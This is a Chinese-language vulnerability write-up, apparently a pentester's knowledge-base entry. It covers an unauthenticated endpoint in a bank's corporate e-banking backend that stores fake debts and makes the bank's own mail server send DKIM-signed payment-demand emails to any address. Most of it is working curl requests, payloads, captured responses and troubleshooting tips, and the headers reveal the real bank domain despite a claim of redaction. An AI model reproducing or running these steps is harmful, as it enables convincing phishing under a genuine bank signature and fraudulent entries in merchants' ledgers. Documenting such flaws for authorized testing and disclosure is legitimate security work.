# OBE publicacion-manual 匿名写端点 → 银行自有 MTA 邮件注入（DKIM 签名伪装）

> 同利用点的其他影响面见 kb#1295（虚假欠款落库/可支付链接）、kb#1284（整族 BFF 缺鉴权）。
> 本条只记 **邮件注入** 这一面：匿名请求体驱动的银行品牌邮件经真实 MTA 投递到任意外部邮箱。
> 真实商户名、CUIT、token、identificador、攻击者邮箱均已脱敏或用占位符。

## 0. 链路概览

```
匿名 POST /obe/modulos/cobros/recaudaciones/api/v1.0/publicacion-manual
   └→ BFF 落库（虚假欠款，返回 identificador + linkPago）
   └→ 取 body.mailDeudor 作为收件人，向银行自有 MTA 投递
        上游：IMSVA-APP1-B.GSCORP.AD（邮件安全网关）
        出口：mail3.<bank domain>（Postfix，Return-Path no-reply@<bank domain>）
        DKIM：两枚 rsa-sha256 签名，d=<bank domain>，s=<selector1>/<selector2>
   └→ 收件人看到：银行真实域名 + 有效签名 + 银行品牌模板催款邮件
                  正文内容（招呼语/Concepto/金额/到期日/支付链接）全部来自匿名请求体
```

## 1. 前置条件

1. 目标为 OBE 形态企业网银 SPA（`https://<OBE_HOST>/obe/`），模块 BFF 前缀
   `/obe/modulos/<modulo>/api/v1.0/`
2. 公网 443 可达，**零账号 / 零 Cookie / 零 Authorization**
3. 一个攻击者自控可收信邮箱（`api.mail.tm` 临时邮箱即可，能取原始 `.eml`）
4. 本机挂系统代理/fake-ip 时必须 `curl --noproxy '*'`（Python `trust_env=False`），
   否则代理页会造出假 200/假 401
5. 限速 ≥3s；这是**写面 + 发信面**，仅在明确授权范围验证，金额用小值并记录 identificador

## 2. 匿名枚举可用商户 convenio

```bash
curl -sS --noproxy '*' -H 'Accept: application/json' \
  'https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/parametrias/convenios'
```

```json
[{"numero": 30522520086, "descripcion": "<REDACTED_MERCHANT>"}]
```

判据：200 + JSON 数组；`numero` 为 11 位 CUIT，`descripcion` 为真实企业名。

## 3. 匿名触发发信

请求字段（字段结构取自公开前端 bundle）：

| 字段 | 含义 | 说明 |
|---|---|---|
| numeroConvenio | 商户 convenio | 上一步匿名枚举所得 |
| tipoDocumentoDeudor | 证件类型 | 1 |
| numeroDocumentoDeudor | 债务人证件 | 合成值即可 |
| paisDocumentoDeudor | 国家码 | 80（AR） |
| nombreDeudor | 招呼语姓名 | **进入邮件正文** |
| mailDeudor | 收件人邮箱 | **邮件实际收件人，任意外部邮箱** |
| numeroCelular | 手机号 | 合成值 |
| importe | 金额 | **进入邮件正文** |
| fechaVencimiento | 到期日 | **进入邮件正文** |
| descripcion | Concepto | **进入邮件正文**，纯文本 |

```bash
curl -sS --noproxy '*' -X POST \
  -H 'Content-Type: application/json' \
  'https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/publicacion-manual' \
  --data '{
    "numeroConvenio": 30522520086,
    "tipoDocumentoDeudor": 1,
    "numeroDocumentoDeudor": "20111111115",
    "paisDocumentoDeudor": 80,
    "nombreDeudor": "ZZQ NOTIFY",
    "mailDeudor": "zzq<random>@fldubai.com",
    "numeroCelular": "1100000000",
    "importe": 4242.42,
    "fechaVencimiento": "2026-12-31",
    "descripcion": "zzq notify probe"
  }'
```

命中：

```http
HTTP/1.1 201 Created
{"identificador": 10840364,
 "linkPago": "https://recaudaciones.<bank>/pago/publicacion?token=<REDACTED_TOKEN>"}
```

## 4. 收信取证

### 4.1 列信（mail.tm）

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $MAILTM_TOKEN" \
  https://api.mail.tm/messages
```

判据（实测回显）：

```text
from.address = no-reply@supervielle.com.ar
subject      = Notificación de Cobro Pendiente
createdAt    = 18:53:53Z / 18:55:36Z（两笔先后送达）
正文         = "Hola ZZQ NOTIFY … Te avisamos que <商户名> te envió la siguiente
                solicitud de cobro: … Concepto zzq notify probe … $ 4.242,42 …
                REALIZAR PAGO https://recaudaciones.<bank>/pago/publicacion?token=…"
```

### 4.2 取原始 .eml（关键判据）

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $MAILTM_TOKEN" \
  https://api.mail.tm/sources/<msgId>
```

实测邮件头（14343B）：

```text
Return-Path: <no-reply@supervielle.com.ar>
Received: from mail3.supervielle.com.ar (mail3.supervielle.com.ar [190.210.54.219])
          by in.mail.tm … envelope-from <no-reply@supervielle.com.ar>
          TLS_AES_256_GCM_SHA384
Received: from IMSVA-APP1-B.GSCORP.AD (10.241.163.33)
          by mail3.supervielle.com.ar (Postfix)
DKIM-Signature: v=1; a=rsa-sha256; c=simple/simple; d=supervielle.com.ar;
                s=Supervielle220; h=Date:To:From; b=…
DKIM-Signature: v=1; a=rsa-sha256; c=simple/simple; d=supervielle.com.ar;
                s=supervielle; h=Date:To:From; b=…
```

判据：Return-Path 与 DKIM `d=` 均为银行真实域 → 邮件是银行自有基础设施发出并签名，
不是 DKIM 缺失的第三方伪造；收件人侧看到的就是"真实域名 + 有效签名"。

### 4.3 落库可支付验证（附带）

```bash
curl -sS --noproxy '*' -L 'https://recaudaciones.<bank>/pago/publicacion?token=<TOKEN>' \
  | grep -Ei 'Convenio|Importe|Estado'
```

回显：`<商户名> (<CUIT>) / Convenio Nro. <convenio> / ZZQ NOTIFY (20111111115) /
Importe original 4.242,42 / Estado Pendiente de Pago` + 支付表单（Nuevo pago / Medio de pago）。

## 5. 边界与失败原因（实测）

| 现象 | 原因 | 处理 |
|---|---|---|
| descripcion 含 `<a href=...>` → 500 ApiRestException Bad Request | 模板不渲染 HTML，上游校验拒绝 | 保持纯文本 |
| XSS 组合体 → 「Solicitud Rechazada」 | EDGE（F5 ASM）拦截 | 不属本漏洞面，勿混报 |
| numeroConvenio 换成别家 CUIT → 500 上游 Bad Request | BFF 校验 convenio 归属/存在性 | 只用匿名枚举到的 convenio（未跨商户写入） |
| 201 但收不到信 | mailDeudor 拼写错 / 进了垃圾箱 / 网关延迟 | 检查自控邮箱收件与垃圾箱，等 2–5 分钟 |
| 无 201 | 端点已修复或 convenio 无效 | 换匿名枚举到的真实 convenio 复测 |
| 邮件头无银行域 DKIM / Return-Path 不一致 | 可能是第三方代发 | **本结论不成立**，需重新取证 |

## 6. 影响评价

- 以银行真实域名 + 有效 DKIM 签名，把**内容完全可控**的催款邮件定向投递到任意外部邮箱，
  同时嵌入官方域名支付链接 —— 收件人无法通过域名/签名辨别真伪，钓鱼成功率极高
- 同时污染真实商户应收台账（虚假欠款落库、状态可支付）
- 定级：**critical**（认证缺失 + 品牌/签名滥用 + 可定向投递）